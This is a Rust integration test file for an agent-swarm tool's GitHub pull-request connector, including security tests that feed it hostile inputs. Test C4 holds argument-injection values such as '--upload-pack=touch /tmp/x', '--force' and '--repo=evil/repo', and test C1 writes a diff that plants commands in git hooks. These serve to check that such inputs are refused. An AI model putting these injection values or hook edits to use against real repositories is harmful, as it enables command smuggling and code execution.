//! Step 6f: generic Ring-0 external adapter protocol (`apply`, `revert`, `poll` -> Outside/tainted)
//! and end-to-end verification of the Ring-2 `ekip/connectors/gh_pr.py` GitHub PR + CodeRabbit connector.

#[path = "common/plain.rs"]
mod plain;

use kernel::node::{Node, Options};
use kernel::Kernel;
use serde_json::{json, Value};
use std::collections::{BTreeMap, HashSet};
use std::path::PathBuf;
use std::process::Command;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{SystemTime, UNIX_EPOCH};

const EKIP: &str = env!("CARGO_BIN_EXE_ekip");

struct Bench {
    base: PathBuf,
    dir: PathBuf,
    state: PathBuf,
}

impl Bench {
    fn new(tag: &str) -> Self {
        static N: AtomicUsize = AtomicUsize::new(0);
        let uniq = format!(
            "ekip-6f-{tag}-{}-{}-{}",
            std::process::id(),
            N.fetch_add(1, Ordering::Relaxed),
            SystemTime::now().duration_since(UNIX_EPOCH).unwrap().as_nanos()
        );
        let base = std::env::temp_dir().join(uniq);
        let dir = base.join("repo");
        let state = base.join("state");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::create_dir_all(&state).unwrap();
        Bench { base, dir, state }
    }

    fn command(&self, args: &[&str]) -> Command {
        let mut c = plain::command(EKIP);
        c.current_dir(&self.dir).env("EKIP_STATE", &self.state).args(args);
        c
    }

    fn ok(&self, args: &[&str]) -> String {
        let out = self.command(args).output().unwrap();
        let stdout = String::from_utf8_lossy(&out.stdout).into_owned();
        let stderr = String::from_utf8_lossy(&out.stderr).into_owned();
        assert_eq!(out.status.code(), Some(0), "args={args:?}\nstdout={stdout}\nstderr={stderr}");
        stdout
    }

    /// One node tick with the node's clock `ahead_ms` in the future: a delay that has run out.
    fn node_step_at(&self, ahead_ms: u64) {
        // EKIP_STATE is the process's: tests running side by side take turns with it
        static TURN: Mutex<()> = Mutex::new(());
        let _turn = TURN.lock().unwrap_or_else(|e| e.into_inner());
        std::env::set_var("EKIP_STATE", &self.state);
        let k = Kernel::open(&self.dir).unwrap();
        let clock: kernel::node::Clock = Arc::new(move || kernel::kernel::wall_clock() + ahead_ms);
        let mut node = Node::new(k, clock, Options::default(), BTreeMap::new(), "http://127.0.0.1:1/mcp".into(), Arc::new(Mutex::new(HashSet::new()))).unwrap();
        node.tick().unwrap();
    }

    /// Run one node tick (advancing holds / releases / undos) against this swarm.
    fn node_step(&self) {
        self.node_step_at(0);
    }
}

impl Drop for Bench {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.base);
    }
}

#[test]
fn external_adapter_applies_reverts_and_polls_tainted_outside_events() {
    let b = Bench::new("ext-adapter");
    b.ok(&["init", "--as", "ada"]);
    let outbox_json: Value = serde_json::from_str(
        b.ok(&["outbox", "ext", "--kind", "notify=approval", "--inbound", "ext-in", "--as", "ada"]).trim(),
    )
    .unwrap();
    assert!(outbox_json["inbound_space"].is_string(), "{outbox_json}");
    assert!(outbox_json["inbound_adapter"].is_string(), "{outbox_json}");

    // Non-person actor emits an action into `ext` -> held for approval
    b.ok(&["id", "bot"]);
    b.ok(&["grant", "write", "--in", "ext", "--to", "bot", "--as", "ada"]);
    let act = b.ok(&["emit", "--in", "ext", "--tag", "do:notify", "--body", "hello outside", "--as", "bot"]).trim().to_string();
    b.node_step();

    // Approve the held action
    let holds_json = b.ok(&["holds", "--json"]);
    let hold_id = holds_json
        .lines()
        .filter_map(|l| serde_json::from_str::<Value>(l).ok())
        .find_map(|v| (v["act"] == act).then(|| v["hold"].as_str().map(String::from)).flatten())
        .expect("hold card for action");
    b.ok(&["answer", &hold_id, "yes", "--as", "ada"]);
    b.node_step();

    // Tiny external connector script logging calls and returning 1 inbound event on first poll
    let log_file = b.base.join("ext-calls.jsonl");
    let script = b.base.join("connector.py");
    std::fs::write(
        &script,
        format!(
            r#"import json, sys
req = json.loads(sys.stdin.read())
with open({log_path:?}, "a") as f:
    f.write(json.dumps(req) + "\n")
op = req["op"]
if op == "apply":
    print(json.dumps({{"ok": True, "outside": "ext-id-" + req["act"][:8]}}))
elif op == "revert":
    print(json.dumps({{"ok": True}}))
elif op == "poll":
    cur = req.get("cursor") or {{}}
    if cur.get("done"):
        print(json.dumps({{"ok": True, "events": [], "cursor": cur}}))
    else:
        print(json.dumps({{"ok": True, "events": [{{"body": "incoming webhook payload", "tags": ["webhook"]}}], "cursor": {{"done": True}}}}))
"#,
            log_path = log_file.to_str().unwrap()
        ),
    )
    .unwrap();

    // First adapter tick: applies action + polls 1 inbound event
    b.ok(&["adapter", "ext", "--once", "--inbound", "ext-in", "--", "python3", script.to_str().unwrap()]);

    // Second adapter tick: cursor persisted -> 0 new inbound events
    b.ok(&["adapter", "ext", "--once", "--inbound", "ext-in", "--", "python3", script.to_str().unwrap()]);

    // Inbound event is present and AUTOMATICALLY stamped Origin::Outside + tainted=true
    let all_in = b.ok(&["query", "--in", "ext-in", "--as", "ada"]);
    let in_events: Vec<Value> = all_in
        .lines()
        .filter_map(|l| serde_json::from_str::<Value>(l).ok())
        .filter(|v| v.get("event").is_some())
        .collect();
    assert_eq!(in_events.len(), 1, "expected exactly 1 deduplicated inbound event: {all_in}");
    assert_eq!(in_events[0]["origin"], "outside");
    assert_eq!(in_events[0]["tainted"], true);
    assert_eq!(in_events[0]["event"]["body"], "incoming webhook payload");

    // Clean filter (`--tainted false`) MUST exclude it
    let clean_in = b.ok(&["query", "--in", "ext-in", "--tainted", "false", "--as", "ada"]);
    let clean_count = clean_in.lines().filter_map(|l| serde_json::from_str::<Value>(l).ok()).filter(|v| v.get("event").is_some()).count();
    assert_eq!(clean_count, 0, "outside adapter events must never pass clean filter: {clean_in}");

    // Undo the action -> node emits inverse `go` -> external adapter receives `revert` with `outside` id
    b.ok(&["undo", &act, "--as", "ada"]);
    b.node_step();
    b.ok(&["adapter", "ext", "--once", "--", "python3", script.to_str().unwrap()]);

    let calls: Vec<Value> = std::fs::read_to_string(&log_file)
        .unwrap()
        .lines()
        .map(|l| serde_json::from_str(l).unwrap())
        .collect();
    let revert = calls.iter().find(|c| c["op"] == "revert").expect("revert call recorded");
    assert_eq!(revert["act"], act);
    assert_eq!(revert["outside"], format!("ext-id-{}", &act[..8]));
}

#[test]
fn gh_pr_connector_opens_pr_closes_on_undo_and_polls_coderabbit_reviews() {
    let b = Bench::new("gh-pr");
    let connector = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("connectors").join("gh_pr.py");
    assert!(connector.is_file(), "missing connector at {}", connector.display());

    // 1. Set up a real bare git remote and a clean local repo inside b.dir
    let remote = b.base.join("remote.git");
    assert!(plain::command("git").args(["init", "--bare"]).arg(&remote).status().unwrap().success());
    assert!(plain::command("git").args(["init", "-b", "main"]).current_dir(&b.dir).status().unwrap().success());
    std::fs::write(b.dir.join("hello.txt"), "hello world\n").unwrap();
    assert!(plain::command("git").args(["add", "hello.txt"]).current_dir(&b.dir).status().unwrap().success());
    assert!(plain::command("git")
        .args(["-c", "user.name=ada", "-c", "user.email=ada@example.com", "commit", "-m", "initial"])
        .current_dir(&b.dir)
        .status()
        .unwrap()
        .success());
    assert!(plain::command("git").args(["remote", "add", "origin"]).arg(&remote).current_dir(&b.dir).status().unwrap().success());
    assert!(plain::command("git").args(["push", "-u", "origin", "main"]).current_dir(&b.dir).status().unwrap().success());

    // 2. Create a mock `gh` CLI binary that logs calls and returns deterministic PR/CodeRabbit JSON
    let gh_log = b.base.join("gh-calls.log");
    let mock_gh = b.base.join("mock-gh");
    std::fs::write(
        &mock_gh,
        format!(
            r#"#!/usr/bin/env python3
import json, sys
args = sys.argv[1:]
with open({log:?}, "a") as f:
    f.write(json.dumps(args) + "\n")
if args[:2] == ["pr", "create"]:
    print("https://github.com/acme/demo/pull/42")
elif args[:2] == ["pr", "close"]:
    print("Closed pull request #42")
elif args[:2] == ["pr", "view"]:
    print(json.dumps({{
        "number": 42,
        "url": "https://github.com/acme/demo/pull/42",
        "state": "OPEN",
        "comments": [],
        "reviews": [{{
            "id": "rev-1",
            "author": {{"login": "coderabbitai[bot]"}},
            "state": "CHANGES_REQUESTED",
            "body": "Please add a newline check."
        }}],
        "statusCheckRollup": [{{
            "name": "cargo-test",
            "conclusion": "FAILURE",
            "completedAt": "2026-12-07T12:00:00Z",
            "detailsUrl": "https://github.com/acme/demo/actions/runs/99"
        }}]
    }}))
else:
    sys.stderr.write("unexpected gh args: " + str(args) + "\n")
    sys.exit(1)
"#,
            log = gh_log.to_str().unwrap()
        ),
    )
    .unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&mock_gh, std::fs::Permissions::from_mode(0o755)).unwrap();
    }

    // 3. Init swarm, create `patches` space, and declare `github` outbox with `--read patches --inbound github-in`
    b.ok(&["init", "--as", "ada"]);
    b.ok(&["space", "patches", "--as", "ada"]);
    b.ok(&["outbox", "github", "--kind", "pr_open=approval", "--read", "patches", "--inbound", "github-in", "--as", "ada"]);

    // 4. Store a real unified diff as a blob event in `patches`
    let diff_file = b.base.join("change.diff");
    std::fs::write(
        &diff_file,
        "diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1 +1,2 @@\n hello world\n+hello ekip\n",
    )
    .unwrap();
    let diff_event = b.ok(&["emit", "--in", "patches", "--body-file", diff_file.to_str().unwrap(), "--as", "ada"]).trim().to_string();

    // 5. Non-person actor emits `do:pr_open` into `github` -> held, approved by ada, carried by `gh_pr.py`
    b.ok(&["id", "bot"]);
    b.ok(&["grant", "write", "--in", "github", "--to", "bot", "--as", "ada"]);
    // a ref names only what its writer can read
    b.ok(&["grant", "read", "--in", "patches", "--to", "bot", "--as", "ada"]);
    let action_body = json!({
        "diff": diff_event,
        "title": "Add greeting from ekip",
        "body": "Automated PR from Stage B test."
    })
    .to_string();
    // C2: the action names the diff it sends in its refs too
    let act = b.ok(&["emit", "--in", "github", "--tag", "do:pr_open", "--body", &action_body, "--ref", &diff_event, "--as", "bot"]).trim().to_string();
    b.node_step();

    let holds_json = b.ok(&["holds", "--json"]);
    let hold_id = holds_json
        .lines()
        .filter_map(|l| serde_json::from_str::<Value>(l).ok())
        .find_map(|v| (v["act"] == act).then(|| v["hold"].as_str().map(String::from)).flatten())
        .expect("hold card");
    b.ok(&["answer", &hold_id, "yes", "--as", "ada"]);
    b.node_step();

    let out = b
        .command(&[
            "adapter",
            "github",
            "--once",
            "--inbound",
            "github-in",
            "--",
            "python3",
            connector.to_str().unwrap(),
            "--repo",
            b.dir.to_str().unwrap(),
            "--poll-every",
            "0",
        ])
        .env("EKIP_GH_BIN", &mock_gh)
        .output()
        .unwrap();
    assert_eq!(out.status.code(), Some(0), "stderr={}", String::from_utf8_lossy(&out.stderr));

    // Verify branch `ekip/<act[:12]>` was pushed to bare remote with patched content
    let branch = format!("ekip/{}", &act[..12]);
    let pushed = plain::command("git").args(["show", &format!("{branch}:hello.txt")]).current_dir(&remote).output().unwrap();
    assert!(pushed.status.success(), "branch {branch} not pushed to remote");
    assert_eq!(String::from_utf8_lossy(&pushed.stdout), "hello world\nhello ekip\n");

    // Verify user's main working tree was NOT dirtied
    assert_eq!(std::fs::read_to_string(b.dir.join("hello.txt")).unwrap(), "hello world\n");

    // Verify inbound CodeRabbit review + failing CI landed in `github-in` stamped Outside + tainted
    let gh_in = b.ok(&["query", "--in", "github-in", "--as", "ada"]);
    let events: Vec<Value> = gh_in.lines().filter_map(|l| serde_json::from_str::<Value>(l).ok()).filter(|v| v.get("event").is_some()).collect();
    assert_eq!(events.len(), 3, "expected the review, the failing CI and that it is open: {gh_in}");
    assert!(gh_in.contains("[PR #42 OPEN] https://github.com/acme/demo/pull/42"), "{gh_in}");
    assert!(events.iter().all(|e| e["origin"] == "outside" && e["tainted"] == true), "{gh_in}");
    assert!(gh_in.contains("coderabbitai[bot]") && gh_in.contains("cargo-test"), "{gh_in}");

    // Second poll emits 0 duplicates
    let out2 = b
        .command(&[
            "adapter",
            "github",
            "--once",
            "--inbound",
            "github-in",
            "--",
            "python3",
            connector.to_str().unwrap(),
            "--repo",
            b.dir.to_str().unwrap(),
            "--poll-every",
            "0",
        ])
        .env("EKIP_GH_BIN", &mock_gh)
        .output()
        .unwrap();
    assert_eq!(out2.status.code(), Some(0));
    let events_after: Vec<Value> = b
        .ok(&["query", "--in", "github-in", "--as", "ada"])
        .lines()
        .filter_map(|l| serde_json::from_str::<Value>(l).ok())
        .filter(|v| v.get("event").is_some())
        .collect();
    assert_eq!(events_after.len(), 3, "second poll must deduplicate");

    // Undo the PR action -> `gh pr close https://github.com/acme/demo/pull/42`
    b.ok(&["undo", &act, "--as", "ada"]);
    b.node_step();
    let out3 = b
        .command(&[
            "adapter",
            "github",
            "--once",
            "--",
            "python3",
            connector.to_str().unwrap(),
            "--repo",
            b.dir.to_str().unwrap(),
            "--poll-every",
            "0",
        ])
        .env("EKIP_GH_BIN", &mock_gh)
        .output()
        .unwrap();
    assert_eq!(out3.status.code(), Some(0), "stderr={}", String::from_utf8_lossy(&out3.stderr));

    let calls = std::fs::read_to_string(&gh_log).unwrap();
    assert!(calls.contains("\"pr\", \"create\"") && calls.contains(&branch), "{calls}");
    assert!(calls.contains("\"pr\", \"close\", \"https://github.com/acme/demo/pull/42\""), "{calls}");
}

// ---------------------------------------------------------------------------------------------
// Review of 6f/6g (7 December): the connector against hostile actions. One bench: a bare remote,
// a clean local repository with its hooks in the tree (as husky or pre-commit set them up), a
// mock `gh` that logs its arguments, and a swarm with a `github` outbox.

fn git(dir: &std::path::Path, args: &[&str]) {
    let out = plain::command("git").args(args).current_dir(dir).output().unwrap();
    assert!(out.status.success(), "git {args:?}: {}", String::from_utf8_lossy(&out.stderr));
}

struct Gh {
    b: Bench,
    remote: PathBuf,
    gh_log: PathBuf,
    mock_gh: PathBuf,
    connector: PathBuf,
    /// A file a hook writes when it runs: it must never exist.
    marker: PathBuf,
}

impl Gh {
    /// `kinds` as `outbox --kind` takes them.
    fn new(tag: &str, kinds: &[&str]) -> Gh {
        let b = Bench::new(tag);
        let connector = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("connectors").join("gh_pr.py");
        let remote = b.base.join("remote.git");
        let marker = b.base.join("hook-ran");
        assert!(plain::command("git").args(["init", "--bare", "-b", "main"]).arg(&remote).status().unwrap().success());
        git(&b.dir, &["init", "-b", "main"]);
        std::fs::write(b.dir.join("hello.txt"), "hello world\n").unwrap();
        // hooks kept in the tree, as husky and pre-commit keep them; a harmless one to start
        std::fs::create_dir_all(b.dir.join(".githooks")).unwrap();
        for hook in ["pre-commit", "pre-push", "post-checkout", "commit-msg", "post-commit"] {
            let path = b.dir.join(".githooks").join(hook);
            std::fs::write(&path, "#!/bin/sh\nexit 0\n").unwrap();
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
            }
        }
        git(&b.dir, &["add", "-A"]);
        git(&b.dir, &["-c", "user.name=ada", "-c", "user.email=ada@example.com", "commit", "-m", "initial"]);
        git(&b.dir, &["config", "core.hooksPath", ".githooks"]);
        git(&b.dir, &["remote", "add", "origin", remote.to_str().unwrap()]);
        git(&b.dir, &["push", "-u", "origin", "main"]);

        let gh_log = b.base.join("gh-calls.log");
        let mock_gh = b.base.join("mock-gh");
        std::fs::write(
            &mock_gh,
            format!(
                r#"#!/usr/bin/env python3
import json, sys
args = sys.argv[1:]
with open({log:?}, "a") as f:
    f.write(json.dumps(args) + "\n")
if args[:2] == ["pr", "create"]:
    print("https://github.com/acme/demo/pull/42")
elif args[:2] == ["pr", "close"]:
    print("Closed pull request #42")
elif args[:2] == ["pr", "comment"]:
    print("https://github.com/acme/demo/pull/42#issuecomment-1")
elif args[:1] == ["api"]:
    pass
elif args[:2] == ["pr", "view"]:
    import os
    if os.path.exists({limited:?}):
        sys.stderr.write("GraphQL: API rate limit already exceeded for user ID 1.\n")
        sys.exit(1)
    seen = {{"number": 42, "url": "https://github.com/acme/demo/pull/42", "state": "OPEN", "comments": [], "reviews": [], "statusCheckRollup": []}}
    try:
        seen.update(json.load(open({view:?})))
    except OSError:
        pass
    # answers for the next looks only, one each, laid over the standing one
    try:
        first = json.load(open({first:?}))
        if first:
            seen.update(first.pop(0))
            json.dump(first, open({first:?}, "w"))
    except OSError:
        pass
    print(json.dumps(seen))
elif args[:2] == ["pr", "merge"]:
    print("Merged")
else:
    sys.stderr.write("unexpected gh args: " + str(args) + "\n")
    sys.exit(1)
"#,
                log = gh_log.to_str().unwrap(),
                view = b.base.join("pr-view.json").to_str().unwrap(),
                first = b.base.join("pr-view-first.json").to_str().unwrap(),
                limited = b.base.join("gh-rate-limited").to_str().unwrap()
            ),
        )
        .unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&mock_gh, std::fs::Permissions::from_mode(0o755)).unwrap();
        }

        b.ok(&["init", "--as", "ada"]);
        b.ok(&["space", "patches", "--as", "ada"]);
        let mut args = vec!["outbox", "github"];
        for k in kinds {
            args.push("--kind");
            args.push(k);
        }
        args.extend(["--read", "patches", "--as", "ada"]);
        b.ok(&args);
        b.ok(&["id", "bot"]);
        b.ok(&["grant", "write", "--in", "github", "--to", "bot", "--as", "ada"]);
        b.ok(&["grant", "write", "--in", "patches", "--to", "bot", "--as", "ada"]);
        b.ok(&["grant", "read", "--in", "patches", "--to", "bot", "--as", "ada"]);
        Gh { b, remote, gh_log, mock_gh, connector, marker }
    }

    /// A diff, as an event in `patches` written by `who`.
    fn diff(&self, text: &str, who: &str) -> String {
        let file = self.b.base.join(format!("d-{}.diff", blake(text)));
        std::fs::write(&file, text).unwrap();
        self.b.ok(&["emit", "--in", "patches", "--body-file", file.to_str().unwrap(), "--as", who]).trim().to_string()
    }

    /// An action of `kind` by the bot, with `refs`.
    fn act(&self, kind: &str, body: &Value, refs: &[&str]) -> String {
        let tag = format!("do:{kind}");
        let body = body.to_string();
        let mut args = vec!["emit", "--in", "github", "--tag", tag.as_str(), "--body", body.as_str()];
        for r in refs {
            args.push("--ref");
            args.push(r);
        }
        args.extend(["--as", "bot"]);
        self.b.ok(&args).trim().to_string()
    }

    fn card(&self, act: &str) -> Value {
        self.b
            .ok(&["holds", "--json"])
            .lines()
            .filter_map(|l| serde_json::from_str::<Value>(l).ok())
            .find(|v| v["act"] == act)
            .unwrap_or_else(|| panic!("no card for {act}"))
    }

    /// Hold it, approve it, release it, and let the connector carry it. Its card after.
    fn carry(&self, act: &str) -> Value {
        self.b.node_step();
        let hold = self.card(act)["hold"].as_str().unwrap().to_string();
        self.b.ok(&["answer", &hold, "yes", "--as", "ada"]);
        self.b.node_step();
        self.adapter();
        self.card(act)
    }

    /// The same for several actions at once: one look, one answer each, one run of the connector.
    fn carry_all(&self, acts: &[String]) -> Vec<Value> {
        self.b.node_step();
        for act in acts {
            let hold = self.card(act)["hold"].as_str().unwrap().to_string();
            self.b.ok(&["answer", &hold, "yes", "--as", "ada"]);
        }
        self.b.node_step();
        self.adapter();
        acts.iter().map(|a| self.card(a)).collect()
    }

    fn adapter(&self) {
        let out = self
            .b
            .command(&["adapter", "github", "--once", "--", "python3", self.connector.to_str().unwrap(), "--repo", self.b.dir.to_str().unwrap(), "--merge-wait", "0"])
            .env("EKIP_GH_BIN", &self.mock_gh)
            .output()
            .unwrap();
        assert_eq!(out.status.code(), Some(0), "stderr={}", String::from_utf8_lossy(&out.stderr));
    }

    /// The adapter run once, with the programs in `bin` before all others.
    fn adapter_with(&self, bin: Option<&PathBuf>) {
        let mut command = self.b.command(&["adapter", "github", "--once", "--", "python3", self.connector.to_str().unwrap(), "--repo", self.b.dir.to_str().unwrap()]);
        if let Some(bin) = bin {
            command.env("PATH", format!("{}:{}", bin.display(), std::env::var("PATH").unwrap_or_default()));
        }
        let out = command.env("EKIP_GH_BIN", &self.mock_gh).output().unwrap();
        assert_eq!(out.status.code(), Some(0), "stderr={}", String::from_utf8_lossy(&out.stderr));
    }

    /// Let an action of a free kind go, and the connector carry it. Its card after.
    fn carry_free(&self, act: &str, bin: Option<&PathBuf>) -> Value {
        self.b.node_step();
        self.adapter_with(bin);
        self.card(act)
    }

    fn undo(&self, act: &str, bin: Option<&PathBuf>) {
        self.b.ok(&["undo", act, "--as", "ada"]);
        self.b.node_step();
        self.adapter_with(bin);
    }

    /// One request asked of the connector itself, with `env` set for it.
    fn ask(&self, req: &Value, env: &[(&str, PathBuf)]) -> Value {
        use std::io::Write;
        let mut child = plain::command("python3")
            .arg(&self.connector)
            .args(["--repo", self.b.dir.to_str().unwrap()])
            .env("EKIP_GH_BIN", &self.mock_gh)
            .env("EKIP_ADAPTER_STATE", self.adapter_state())
            .envs(env.iter().map(|(name, value)| (name, value)))
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        child.stdin.take().unwrap().write_all(req.to_string().as_bytes()).unwrap();
        let out = child.wait_with_output().unwrap();
        serde_json::from_slice(&out.stdout).unwrap_or_else(|e| panic!("{e}: {}", String::from_utf8_lossy(&out.stdout)))
    }

    fn gh_calls(&self) -> String {
        std::fs::read_to_string(&self.gh_log).unwrap_or_default()
    }

    /// What the stand-in `gh pr view` answers from now on, laid over an open pull request #42.
    fn view(&self, fields: &Value) {
        std::fs::write(self.b.base.join("pr-view.json"), fields.to_string()).unwrap();
    }

    /// The folder the adapter gave the connector for its state: where it kept what it opened.
    fn adapter_state(&self) -> PathBuf {
        fn find(dir: &std::path::Path) -> Option<PathBuf> {
            for entry in std::fs::read_dir(dir).ok()?.flatten() {
                let path = entry.path();
                if path.file_name().is_some_and(|n| n == "gh_pr_state.json") {
                    return Some(dir.to_path_buf());
                }
                if path.is_dir() && !path.ends_with(".git") {
                    if let Some(found) = find(&path) {
                        return Some(found);
                    }
                }
            }
            None
        }
        find(&self.b.base).expect("the connector kept its state under the bench")
    }

    /// What the stand-in `gh pr view` answers to its next looks only, one each, before it goes
    /// back to the standing answer.
    fn view_first(&self, looks: &Value) {
        std::fs::write(self.b.base.join("pr-view-first.json"), looks.to_string()).unwrap();
    }

    /// Whether the stand-in `gh pr view` refuses for the account's hourly limit.
    fn rate_limited(&self, on: bool) {
        let mark = self.b.base.join("gh-rate-limited");
        if on {
            std::fs::write(mark, "").unwrap();
        } else {
            let _ = std::fs::remove_file(mark);
        }
    }

    /// How often `gh pr view` was run so far.
    fn views(&self) -> usize {
        self.gh_calls().matches(r#"["pr", "view""#).count()
    }

    /// One `poll` asked of the connector itself, with the state it kept from its own actions,
    /// GitHub being asked every time.
    fn poll(&self, cursor: &Value) -> Value {
        self.poll_with(cursor, &["--poll-every", "0"])
    }

    /// The same with the connector's own arguments: its own pace when there are none.
    fn poll_with(&self, cursor: &Value, args: &[&str]) -> Value {
        use std::io::Write;
        let dir = self.adapter_state();
        let mut child = plain::command("python3")
            .arg(&self.connector)
            .args(["--repo", self.b.dir.to_str().unwrap()])
            .args(args)
            .env("EKIP_GH_BIN", &self.mock_gh)
            .env("EKIP_ADAPTER_STATE", &dir)
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        child.stdin.take().unwrap().write_all(json!({ "op": "poll", "cursor": cursor }).to_string().as_bytes()).unwrap();
        let out = child.wait_with_output().unwrap();
        serde_json::from_slice(&out.stdout).unwrap_or_else(|e| panic!("{e}: {}", String::from_utf8_lossy(&out.stdout)))
    }

    /// A file on a branch of the remote, as the remote holds it.
    fn remote_file(&self, branch: &str, path: &str) -> String {
        let out = plain::command("git").args(["show", &format!("refs/heads/{branch}:{path}")]).current_dir(&self.remote).output().unwrap();
        assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
        String::from_utf8_lossy(&out.stdout).into_owned()
    }

    /// The commits of a branch of the remote, newest first.
    fn remote_log(&self, branch: &str) -> Vec<String> {
        let out = plain::command("git").args(["rev-list", &format!("refs/heads/{branch}")]).current_dir(&self.remote).output().unwrap();
        String::from_utf8_lossy(&out.stdout).lines().map(String::from).collect()
    }

    fn remote_branches(&self) -> String {
        let out = plain::command("git").args(["for-each-ref", "--format=%(refname:short)", "refs/heads"]).current_dir(&self.remote).output().unwrap();
        String::from_utf8_lossy(&out.stdout).into_owned()
    }
}

fn blake(text: &str) -> String {
    use std::hash::{Hash, Hasher};
    let mut h = std::collections::hash_map::DefaultHasher::new();
    text.hash(&mut h);
    format!("{:016x}", h.finish())
}

/// A diff that edits `hello.txt`.
const GREETING: &str = "diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1 +1,2 @@\n hello world\n+hello ekip\n";

/// C1: a diff that rewrites the in-tree hooks runs none of them, on commit, push or checkout.
#[test]
fn c1_a_diff_that_edits_an_in_tree_hook_runs_no_hook() {
    let g = Gh::new("c1-hooks", &["pr_open=approval"]);
    let mark = g.marker.to_str().unwrap();
    let mut diff = String::from(GREETING);
    for hook in ["pre-commit", "pre-push", "post-checkout", "commit-msg", "post-commit"] {
        diff += &format!(
            "diff --git a/.githooks/{hook} b/.githooks/{hook}\n--- a/.githooks/{hook}\n+++ b/.githooks/{hook}\n@@ -1,2 +1,3 @@\n #!/bin/sh\n+echo {hook} >> {mark}\n exit 0\n"
        );
    }
    let d = g.diff(&diff, "ada");
    let act = g.act("pr_open", &json!({ "diff": d, "title": "hooks" }), &[&d]);
    let card = g.carry(&act);
    assert_eq!(card["state"], "done", "{card}");
    // the hooks were in the commit, and none ran
    assert!(g.remote_branches().contains(&format!("ekip/{}", &act[..12])), "{}", g.remote_branches());
    assert!(!g.marker.exists(), "a hook ran: {}", std::fs::read_to_string(&g.marker).unwrap_or_default());
}

/// C4: `branch`, `base` and `pr` are not an agent's to choose freely. A branch is `ekip/` and
/// lower-case letters, digits and dashes; the base is the connector's own setting; a push goes
/// only to a branch this connector opened, and a reply only to a pull request it opened. No
/// value reaches git or gh where it could be read as a flag.
#[test]
fn c4_hostile_branch_base_and_pr_are_refused() {
    let g = Gh::new("c4-hostile", &["pr_open=approval", "pr_push=approval,final", "pr_reply=approval,final"]);
    // a local commit on another branch that was never pushed: a base naming it would push it
    git(&g.b.dir, &["checkout", "-q", "-b", "secret"]);
    std::fs::write(g.b.dir.join("secret.txt"), "not for the remote\n").unwrap();
    git(&g.b.dir, &["add", "secret.txt"]);
    git(&g.b.dir, &["-c", "user.name=ada", "-c", "user.email=ada@example.com", "commit", "-q", "-m", "local only"]);
    git(&g.b.dir, &["checkout", "-q", "main"]);
    // a branch under ekip/ that someone else pushed: the connector did not open it
    git(&g.b.dir, &["push", "-q", "origin", "main:refs/heads/ekip/someone-else"]);
    let main_before = String::from_utf8(plain::command("git").args(["rev-parse", "main"]).current_dir(&g.remote).output().unwrap().stdout).unwrap();

    let d = g.diff(GREETING, "ada");
    let hostile = [
        json!({ "diff": d, "branch": "+main" }),
        json!({ "diff": d, "branch": "main" }),
        json!({ "diff": d, "branch": "--force" }),
        json!({ "diff": d, "branch": "ekip/../main" }),
        json!({ "diff": d, "branch": "ekip/Upper" }),
        // second read: a trailing line break, and a branch that is on the remote and is not ours
        json!({ "diff": d, "branch": "ekip/trailing\n" }),
        json!({ "diff": d, "branch": "ekip/someone-else" }),
        json!({ "diff": d, "base": "secret" }),
        json!({ "diff": d, "base": "--upload-pack=touch /tmp/x" }),
    ];
    let mut acts: Vec<String> = hostile.iter().map(|body| g.act("pr_open", body, &[&d])).collect();
    // a push to a branch this connector did not open, and replies to pull requests it did not
    acts.push(g.act("pr_push", &json!({ "diff": d, "branch": "ekip/someone-else" }), &[&d]));
    acts.push(g.act("pr_reply", &json!({ "pr": "--repo=evil/repo", "body": "hi" }), &[]));
    acts.push(g.act("pr_reply", &json!({ "pr": "https://github.com/other/repo/pull/7", "body": "hi" }), &[]));
    acts.push(g.act("pr_reply", &json!({ "pr": "7", "body": "hi" }), &[]));
    let cards = g.carry_all(&acts);
    for (card, act) in cards.iter().zip(&acts) {
        assert_eq!(card["state"], "failed", "{act}: {card}");
    }
    // nothing reached the remote or gh
    assert_eq!(g.remote_branches().split_whitespace().collect::<Vec<_>>(), ["ekip/someone-else", "main"], "{}", g.remote_branches());
    let theirs = plain::command("git").args(["log", "--format=%s", "ekip/someone-else"]).current_dir(&g.remote).output().unwrap();
    assert_eq!(String::from_utf8_lossy(&theirs.stdout).trim(), "initial", "someone else's branch was pushed to");
    let main_after = String::from_utf8(plain::command("git").args(["rev-parse", "main"]).current_dir(&g.remote).output().unwrap().stdout).unwrap();
    assert_eq!(main_before, main_after);
    assert!(plain::command("git").args(["cat-file", "-e", "secret"]).current_dir(&g.remote).status().unwrap().code() != Some(0));
    assert_eq!(g.gh_calls(), "", "gh was called");

    // what the connector did open, it may push to and reply on
    let open = g.act("pr_open", &json!({ "diff": d, "branch": "ekip/greeting", "title": "--draft" }), &[&d]);
    assert_eq!(g.carry(&open)["state"], "done");
    let more = g.diff("diff --git a/hello.txt b/hello.txt\n--- a/hello.txt\n+++ b/hello.txt\n@@ -1,2 +1,3 @@\n hello world\n hello ekip\n+and more\n", "ada");
    let push = g.act("pr_push", &json!({ "diff": more, "branch": "ekip/greeting" }), &[&more]);
    let reply = g.act("pr_reply", &json!({ "pr": "https://github.com/acme/demo/pull/42", "body": "--help" }), &[]);
    let cards = g.carry_all(&[push.clone(), reply.clone()]);
    assert_eq!(cards[0]["state"], "done", "{}", cards[0]);
    assert_eq!(cards[1]["state"], "done", "{}", cards[1]);
    let shown = plain::command("git").args(["show", "ekip/greeting:hello.txt"]).current_dir(&g.remote).output().unwrap();
    assert_eq!(String::from_utf8_lossy(&shown.stdout), "hello world\nhello ekip\nand more\n");
